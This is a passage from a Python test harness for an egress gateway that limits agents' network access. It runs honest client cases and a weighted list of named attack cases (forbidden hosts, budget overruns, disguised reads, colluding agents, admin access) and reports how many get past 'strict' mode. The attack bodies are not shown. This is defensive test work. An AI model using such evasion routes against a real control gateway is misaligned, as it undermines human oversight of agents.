    j.forget(j.saas)
    return await send_sizes(j, j.a, j.saas, [900, 900])


async def honest_quarantine(j: Job):
    """Quarantine leaves the trusted hosts open, and --off opens the rest again."""
    j.note += " -> quarantine and back"
    j.relay.quarantine(j.a.session)
    if why := await send_sizes(j, j.a, j.llm, [500, 90000]):
        return why
    a = await quietly(j.a.get(j.saas))
    if isinstance(a, Answer) and a.status == 200:
        return "an approved host answered in quarantine"
    j.relay.quarantine(j.a.session, False)
    return await send_sizes(j, j.a, j.saas, [500, 90000])


async def honest_clients(j: Job):
    """Clients with habits of their own, in a session without limits."""
    kind = j.rnd.choice(["Connection: close", "HTTP/1.0", "big headers", "120 requests", "idle for 2 s", "slow upload", "slow reader", "small writes", "lower case", "no body, length 0",
                         "bytes in the path", "early goodbye"])
    j.note += f" -> client: {kind}"
    host, h = j.rnd.choice([j.saas, j.evil]), HEAD(j.rnd)
    c = await j.a.connect(host)
    body = text_body(j.rnd, 30000)
    sent = [("POST", "/big-50", h, body)]
    raw = req("POST", host, "/big-50", body, h)
    n, why = 50, None
    if kind == "Connection: close":
        raw = req("POST", host, "/end-70000", body, h + [("Connection", "close")])
        sent, n = [("POST", "/end-70000", h, body)], 70000
    elif kind == "HTTP/1.0":
        raw = raw.replace(b"HTTP/1.1", b"HTTP/1.0", 1)
    elif kind == "big headers":
        h = h + [(f"X-Big-{k}", "v" * 3000) for k in range(4)]
        raw, sent = req("POST", host, "/big-50", body, h), [("POST", "/big-50", h, body)]
    elif kind == "120 requests":
        sent = []
        for k in range(119):
            why = why or ok(await quietly(c.ask(req("GET", host, f"/big-{k}", None, h))), k)
            sent.append(("GET", f"/big-{k}", h, b""))
        sent.append(("POST", "/big-50", h, body))
    elif kind == "idle for 2 s":
        why = ok(await quietly(c.ask(req("GET", host, "/big-9", None, h))), 9)
        await asyncio.sleep(2)
        sent.insert(0, ("GET", "/big-9", h, b""))
    elif kind in ("slow upload", "small writes"):
        size = 3500 if kind == "slow upload" else 40
        for k in range(0, len(raw), size):
            c.w.write(raw[k:k + size])
            await c.w.drain()
            if kind == "slow upload":
                await asyncio.sleep(0.15)
        raw = b""
    elif kind == "slow reader":
        raw, sent, n = req("GET", host, "/big-3000000", None, h), [("GET", "/big-3000000", h, b"")], 3_000_000
        c.w.write(raw)
        await asyncio.sleep(1)
        raw = b""
    elif kind == "lower case":
        raw = raw.replace(b"Host:", b"host:").replace(b"Content-Length: ", b"content-length:")
    elif kind == "no body, length 0":
        raw, sent = req("POST", host, "/big-50", b"", h), [("POST", "/big-50", h, b"")]
    elif kind == "bytes in the path":
        t = "/a%2Fb/%7Euser/%c3%a9;v=1/big-50?q=a+b%20c&x=%26&e=&url=https://x.example/%3Fa"
        raw, sent = req("PATCH", host, t, body, h), [("PATCH", t, h, body)]
    elif kind == "early goodbye":                                                  # an upload whose answer nobody waits for
        c.w.write(raw)
        await c.w.drain()
        c.close()
        await j.settle(0.3)
        return want(j, host, sent)
    why = why or ok(await quietly(c.ask(raw)), n)
    c.close()
    return why or want(j, host, sent)


async def honest_short_connections(j: Job):
    """300 requests in turn, each on a connection of its own that the agent closes: 1,000 new connections at once are allowed, and never is more than one open."""
    j.note += " -> 300 short connections in turn"
    for k in range(300):
        if why := ok(await quietly(j.a.get(j.saas, f"/big-{k}")), k):
            return f"connection {k + 1}, all earlier ones closed: {why}"
    return None


ATTACKS = [attack_forbidden] * 6 + [attack_budget] * 6 + [attack_together] * 2 + [attack_open_before] * 4 + [attack_race] * 2 + [attack_clean_fetch] * 3 + [
    attack_names, attack_names_of_nobody, attack_everything_at_once] * 2 + [attack_read_in_disguise, attack_openings, attack_first_record, attack_tasks, attack_old_connection, attack_old_connection,
                         attack_two_agents, attack_two_agents, attack_agents_that_talk, attack_source, attack_source, attack_restart] + [attack_admin] * 4 + [attack_fixed_page] * 2
HONEST = [honest_only_outside, honest_only_private, honest_within_budget, honest_within_budget, honest_within_budget, honest_trusted, honest_private_work, honest_download,
          honest_http, honest_http, honest_http, honest_after_refusal, honest_after_refusal, honest_neighbour, honest_tasks, honest_tasks, honest_clean_fetch, honest_parallel,
          honest_fixed_page, honest_approved, honest_shared_host, honest_quarantine, honest_clients, honest_clients, honest_clients, honest_short_connections,
          honest_at_once, honest_at_once]


def plan(seed: int, i: int):
    rnd = random.Random(f"{seed}/{i}")
    fn = attack_many_agents if i % 200 == 100 else rnd.choice(HONEST if i % 2 else ATTACKS)
    front = rnd.choice(["https", "https", "pass", "pass", "core"])
    return fn, front, front != "core" and rnd.random() < 0.25


def prepare(w: World, seed: int, i: int) -> Job:
    _, front, proxied = plan(seed, i)
    j = Job(w, i, seed, front, proxied)
    for a in (j.a, j.b):
        # before the first start of this gateway nothing was there: created now
        w.actors[(NS, a.name)] = (ActorStatus(f"uid-{a.name}", "ACTOR_STATE_RUNNING", instance="first", created=time.time() + 60, changed=time.time() + 60), j.rules())
        w.agents[a.name] = AgentIdentity(a.name, hashlib.sha256(f"key-{a.name}".encode()).digest(), frozenset({f"{a.name}-host.test"}))
        w.names[f"{a.name}-host.test"] = a.name
    for k, z in ZONES.items():
        if z:
            w.zones[j.host[k]] = z
    return j


async def one(w: World, seed: int, i: int, j: Job) -> str | None:
    fn = plan(seed, i)[0]
    try:
        return await asyncio.wait_for(fn(j), 40)
    except Exception as e:  # noqa: BLE001
        return f"SCRIPT {type(e).__name__} {e} {traceback.extract_tb(e.__traceback__)[-1]}"
    finally:
        for c in j.conns:
            c.close()


def where(e) -> str:
    return " < ".join(f"{pathlib.Path(x.filename).name}:{x.lineno} {x.name}" for x in reversed(traceback.extract_tb(e.__traceback__))) if e else "?"


async def run(seed: int, numbers: list[int], base: str, k: int):
    crashes: list = []
    asyncio.get_running_loop().set_exception_handler(lambda _, ctx: crashes.append(f"{ctx.get('message')}: {ctx.get('exception')!r} at {where(ctx.get('exception'))}"))
    out, worlds = {}, {}
    root = pathlib.Path(base) / str(k)
    root.mkdir()
    alone = [i for i in numbers if plan(seed, i)[0] is attack_restart]
    shared = [i for i in numbers if i not in alone]
    groups = [shared] + [[i] for i in alone]
    for g, group in enumerate(groups):
        for mode in ("off", "strict"):
            mine = [i for i in group if mode == "strict" or i % 2 == 0]
            if not mine:
                continue
            w = World(root / f"{mode}{g}", mode)
            jobs = {i: prepare(w, seed, i) for i in mine}
            await w.start()
            gate = asyncio.Semaphore(3)

            async def go(i):
                async with gate:
                    t = time.time()
                    why = await one(w, seed, i, jobs[i])
                    out[(mode, i)] = (why, jobs[i].note, time.time() - t)
            await asyncio.gather(*map(go, mine))
            w.stop()
    return out, crashes


def part(args):
    socket.getaddrinfo = _loopback_only
    return asyncio.run(run(*args))


def main() -> int:
    p = argparse.ArgumentParser()
    p.add_argument("--seed", type=int, required=True)
    p.add_argument("--cases", type=int, default=280)
    p.add_argument("--only", type=int)
    p.add_argument("-v", action="store_true")
    a = p.parse_args()
    numbers = list(range(a.cases)) if a.only is None else [a.only]
    t = time.time()
    with tempfile.TemporaryDirectory() as tmp, ProcessPoolExecutor(4) as pool:
        parts = list(pool.map(part, [(a.seed, numbers[k::4], tmp, k) for k in range(4) if numbers[k::4]]))
    out = {k: v for p_, _ in parts for k, v in p_.items()}
    crashes = [c for _, cs in parts for c in cs]
    attacks, honest = [i for i in numbers if i % 2 == 0], [i for i in numbers if i % 2]
    real = [i for i in attacks if out[("off", i)][0] and not out[("off", i)][0].startswith("SCRIPT")]
    bad = 0
    kinds = collections.Counter()
    for i in numbers:
        why, note, took = out[("strict", i)]
        name = plan(a.seed, i)[0].__name__
        kinds[name] += 1
        if a.v:
            print(f"  {i} {name} [{note}] {took:.1f}s: {why or 'ok'}" + (f" | off: {out[('off', i)][0]}" if i % 2 == 0 else ""))
        elif why:
            print(f"FAILED seed={a.seed} case={i} {'honest' if i % 2 else 'attack'} [{name.partition('_')[2]}] {note} {why}")
        elif i % 2 == 0 and i not in real:
            print(f"does not arrive without protection: case={i} {name} [{out[('off', i)][1]}] {out[('off', i)][0] or ''}")
    through = [i for i in attacks if out[("strict", i)][0]]
    wrong = [i for i in honest if out[("strict", i)][0]]
    print(f"attacks: {len(through)} got through of {len(real)} that arrive without protection ({len(attacks) - len(real)} more do not arrive there either)")
    print(f"honest requests: {len(wrong)} went wrong of {len(honest)}")
    print("kinds:", dict(kinds))
    for c, n in collections.Counter(crashes).most_common(5):
        print(f"the gateway did not expect this ({n} times): {c}")
    print(f"{time.time() - t:.0f} s")
    return 2 if crashes else 1 if through or wrong else 0


if __name__ == "__main__":
    sys.exit(main())
